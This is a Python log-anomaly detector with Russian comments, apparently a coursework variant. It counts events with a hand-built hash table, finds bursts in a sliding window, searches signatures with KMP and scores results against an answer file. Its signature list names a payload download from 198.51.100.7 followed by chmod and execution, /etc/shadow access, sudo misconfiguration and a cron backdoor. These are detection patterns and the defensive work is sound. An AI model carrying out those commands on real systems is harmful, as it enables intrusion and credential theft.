from __future__ import annotations

import argparse
import json
import random
import statistics
import time
from bisect import bisect_left
from collections import Counter
from datetime import datetime

Record = tuple[float, str, str, str]

WINDOW = 10.0

# Параметры варианта. Для приложенных logs_events.csv/logs_answers.json.
BURST_EVENT_TYPE = "net_conn"
BURST_THRESHOLD = 20

DEFAULT_SIGNATURES = [
    "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
    "cmd=chmod +x /tmp/.cache.bin",
    "cmd=/tmp/.cache.bin",
    "path=/etc/shadow",
    "target=root method=sudo-misconfig",
    "path=/etc/cron.d/backdoor",
]


# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием
# ---------------------------------------------------------------------------


class HashTable:
    """Хеш-таблица «ключ → значение» с цепочками."""

    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    @staticmethod
    def _hash(key: object) -> int:
        """Собственная хеш-функция: FNV-подобная по строковому представлению ключа."""
        if isinstance(key, tuple):
            s = "\x1f".join(map(str, key))
        else:
            s = str(key)
        h = 2166136261
        for ch in s:
            h ^= ord(ch)
            h = (h * 16777619) & 0xFFFFFFFF
        return h

    def _index(self, key: object) -> int:
        return self._hash(key) % self.capacity

    def _rehash(self, new_capacity: int) -> None:
        old_items: list[tuple[object, object]] = []
        for bucket in self.buckets:
            old_items.extend(bucket)

        self.capacity = new_capacity
        self.buckets = [[] for _ in range(new_capacity)]
        self.size = 0

        for key, value in old_items:
            self._put_no_resize(key, value)

    def _put_no_resize(self, key: object, value: object) -> None:
        bucket = self.buckets[self._index(key)]
        for i, (k, _v) in enumerate(bucket):
            if k == key:
                bucket[i] = (key, value)
                return
        bucket.append((key, value))
        self.size += 1

    def put(self, key: object, value: object) -> None:
        """Вставка/обновление. Амортизированно O(1)."""
        bucket = self.buckets[self._index(key)]
        for i, (k, _v) in enumerate(bucket):
            if k == key:
                bucket[i] = (key, value)
                return

        bucket.append((key, value))
        self.size += 1

        # Коэффициент заполнения не выше 0.75.
        if self.size > 0.75 * self.capacity:
            self._rehash(self.capacity * 2)

    def get(self, key: object, default: object = None) -> object:
        """Поиск по ключу. В среднем O(1)."""
        bucket = self.buckets[self._index(key)]
        for k, v in bucket:
            if k == key:
                return v
        return default

    def items(self) -> list[tuple[object, object]]:
        result: list[tuple[object, object]] = []
        for bucket in self.buckets:
            result.extend(bucket)
        return result


# ---------------------------------------------------------------------------
# 2. Этапы детектора
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение CSV «timestamp;process;event_type;details»."""
    records: list[Record] = []
    with open(path, "r", encoding="utf-8") as f:
        for line in f:
            line = line.rstrip("\n\r")
            if not line or line.startswith("timestamp"):
                continue
            parts = line.split(";", 3)
            if len(parts) < 4:
                continue
            ts_s, process, event_type, details = parts
            ts_s = ts_s.strip()

            if "T" in ts_s or "-" in ts_s:
                t = datetime.fromisoformat(ts_s).timestamp()
            else:
                t = float(ts_s)

            records.append((t, process.strip(), event_type.strip(), details))
    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты (process, event_type) на собственной HashTable. O(n) в среднем."""
    ht = HashTable()
    for _t, process, event_type, _details in records:
        key = (process, event_type)
        current = ht.get(key, 0)
        ht.put(key, int(current) + 1)  # type: ignore[arg-type]
    return ht


def burst_windows(
    records: list[Record],
    event_type: str,
    window: float,
    threshold: int,
) -> list[tuple[float, float, int]]:
    """Окна [t; t+window), где событий event_type больше threshold.

    Один проход методом двух указателей по временам событий нужного типа.
    Сложность: O(n + k), где k — число событий типа.
    """
    times = [r[0] for r in records if r[2] == event_type]
    result: list[tuple[float, float, int]] = []

    right = 0
    for left, t0 in enumerate(times):
        if right < left:
            right = left
        limit = t0 + window
        while right < len(times) and times[right] < limit:
            right += 1
        cnt = right - left
        if cnt > threshold:
            result.append((t0, limit, cnt))
    return result


def find_all(text: str, pattern: str) -> list[int]:
    """Все вхождения pattern в text, включая перекрывающиеся, алгоритмом КМП.

    Сложность: O(|text| + |pattern|).
    """
    if not pattern:
        return []

    m = len(pattern)
    pi = [0] * m
    j = 0

    # Префикс-функция.
    for i in range(1, m):
        while j > 0 and pattern[i] != pattern[j]:
            j = pi[j - 1]
        if pattern[i] == pattern[j]:
            j += 1
        pi[i] = j

    result: list[int] = []
    j = 0
    for i, ch in enumerate(text):
        while j > 0 and ch != pattern[j]:
            j = pi[j - 1]
        if ch == pattern[j]:
            j += 1
        if j == m:
            result.append(i - m + 1)
            j = pi[j - 1]  # разрешаем перекрывающиеся вхождения

    return result


def find_signatures(
    records: list[Record],
    signatures: list[str],
) -> list[tuple[int, str, int]]:
    """Вхождения сигнатур в details: (номер строки, сигнатура, позиция)."""
    hits: list[tuple[int, str, int]] = []
    for idx, (_t, _p, _e, details) in enumerate(records):
        for sig in signatures:
            for pos in find_all(details, sig):
                hits.append((idx, sig, pos))
    return hits


def load_answer_positions(path: str) -> set[int]:
    """Чтение файла-ответа JSON: номера строк с внедрёнными аномалиями."""
    with open(path, "r", encoding="utf-8") as f:
        data = json.load(f)

    answer: set[int] = set()

    for burst in data.get("bursts", []):
        start = int(burst["start_index"])
        end = int(burst["end_index"])
        answer.update(range(start, end + 1))

    for sig in data.get("signatures", []):
        for idx in sig.get("indices", []):
            answer.add(int(idx))

    return answer


def detector_metrics(
    found_lines: set[int],
    answer_lines: set[int],
) -> tuple[float, float]:
    """precision = TP/(TP+FP), recall = TP/(TP+FN)."""
    if not found_lines:
        precision = 0.0
    else:
        tp = len(found_lines & answer_lines)
        precision = tp / len(found_lines)

    if not answer_lines:
        recall = 0.0
    else:
        tp = len(found_lines & answer_lines)
        recall = tp / len(answer_lines)

    return precision, recall


def collect_burst_lines(
    records: list[Record],
    event_type: str,
    window: float,
    threshold: int,
) -> tuple[list[tuple[float, float, int]], set[int]]:
    """Находит всплесковые окна и номера строк событий внутри них."""
    windows = burst_windows(records, event_type, window, threshold)

    pairs = [(i, r[0]) for i, r in enumerate(records) if r[2] == event_type]
    times = [t for _, t in pairs]

    lines: set[int] = set()
    for t0, t1, _cnt in windows:
        lo = bisect_left(times, t0)
        hi = bisect_left(times, t1)
        for j in range(lo, hi):
            lines.add(pairs[j][0])

    return windows, lines


# ---------------------------------------------------------------------------
# 3. Наивные эталоны
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(
    records: list[Record],
    event_type: str,
    window: float,
    threshold: int,
) -> list[tuple[float, float, int]]:
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Самопроверка
# ---------------------------------------------------------------------------


def self_check() -> None:
    # Хеш-таблица.
    ht = HashTable()
    assert ht.get(("sshd", "AUTH_FAIL")) is None
    ht.put(("sshd", "AUTH_FAIL"), 1)
    ht.put(("sshd", "AUTH_FAIL"), 2)
    assert ht.get(("sshd", "AUTH_FAIL")) == 2
    assert len(ht.items()) == 1

    rng = random.Random(0)
    reference: dict = {}
    ht2 = HashTable()
    for _ in range(500):
        key = (f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}")
        value = rng.randint(0, 100)
        reference[key] = value
        ht2.put(key, value)
    assert sorted(ht2.items()) == sorted(reference.items())

    # Частоты.
    assert event_frequencies([]).items() == []
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "cron", "EXEC", "job=backup"),
    ]
    ref = Counter((p, e) for (_t, p, e, _d) in demo)
    assert sorted(event_frequencies(demo).items()) == sorted(ref.items())

    # Окно.
    assert burst_windows([], "AUTH_FAIL", WINDOW, 3) == []
    burst = [(float(i), "sshd", "AUTH_FAIL", "x") for i in range(6)]
    quiet = [(100.0 + 20.0 * i, "sshd", "AUTH_FAIL", "x") for i in range(4)]
    events = burst + quiet
    assert burst_windows(events, "AUTH_FAIL", WINDOW, 4) == \
        _naive_burst_windows(events, "AUTH_FAIL", WINDOW, 4)
    assert burst_windows(quiet, "AUTH_FAIL", WINDOW, 1) == []

    # Сигнатуры.
    text = "abababa segfault at 0xdead segfault"
    for pattern in ("aba", "segfault", "нет такой строки", "a"):
        assert find_all(text, pattern) == _naive_substring_positions(text, pattern)
    rec: list[Record] = [(0.0, "kernel", "MSG", text)]
    assert find_signatures(rec, ["segfault"]) == [
        (0, "segfault", 8),
        (0, "segfault", 27),
    ]

    # Метрики.
    precision, recall = detector_metrics({1, 2, 3}, {2, 3, 4})
    assert abs(precision - 2 / 3) < 1e-9 and abs(recall - 2 / 3) < 1e-9
    assert detector_metrics(set(), {1}) == (0.0, 0.0)

    print("self_check: OK")


# ---------------------------------------------------------------------------
# 5. Бенчмарк
# ---------------------------------------------------------------------------

REPEATS = 5


def bench(fn, *args) -> float:
    fn(*args)  # прогрев
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)


def run_benchmarks(records: list[Record]) -> None:
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]

    for n in sizes:
        prefix = records[:n]
        print(f"\nn={n}:")
        print(f"  частоты:    t={bench(event_frequencies, prefix):.6f} c")
        print(
            f"  окно {WINDOW:.0f} c:   t="
            f"{bench(burst_windows, prefix, BURST_EVENT_TYPE, WINDOW, BURST_THRESHOLD):.6f} c"
        )
        print(
            f"  сигнатуры:  t="
            f"{bench(find_signatures, prefix, DEFAULT_SIGNATURES):.6f} c"
        )


# ---------------------------------------------------------------------------
# 6. Точка входа
# ---------------------------------------------------------------------------


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--log", help="путь к CSV-журналу")
    ap.add_argument("--answers", help="путь к файлу-ответу JSON")
    args = ap.parse_args()

    seed = 45
    random.seed(seed)

    self_check()

    if args.log:
        records = parse_log(args.log)
        print(f"\nпрочитано записей: {len(records)}")

        run_benchmarks(records)

        windows, burst_lines = collect_burst_lines(
            records,
            BURST_EVENT_TYPE,
            WINDOW,
            BURST_THRESHOLD,
        )

        sig_hits = find_signatures(records, DEFAULT_SIGNATURES)
        sig_lines = {idx for idx, _sig, _pos in sig_hits}

        found_lines = burst_lines | sig_lines

        print(f"\nвсплесковых окон: {len(windows)}")
        for t0, t1, cnt in windows[:10]:
            print(f"  окно [{t0:.3f}; {t1:.3f}) count={cnt}")

        print(f"сигнатурных вхождений: {len(sig_hits)}")
        print(f"строк с сигнатурами: {len(sig_lines)}")
        print(f"всего найденных строк-аномалий: {len(found_lines)}")

        if args.answers:
            answer_lines = load_answer_positions(args.answers)
            precision, recall = detector_metrics(found_lines, answer_lines)

            tp = len(found_lines & answer_lines)
            fp = len(found_lines - answer_lines)
            fn = len(answer_lines - found_lines)

            print("\nВерификация по файлу-ответу:")
            print(f"  TP={tp}, FP={fp}, FN={fn}")
            print(f"  precision={precision:.6f}")
            print(f"  recall={recall:.6f}")


if __name__ == "__main__":
    main()
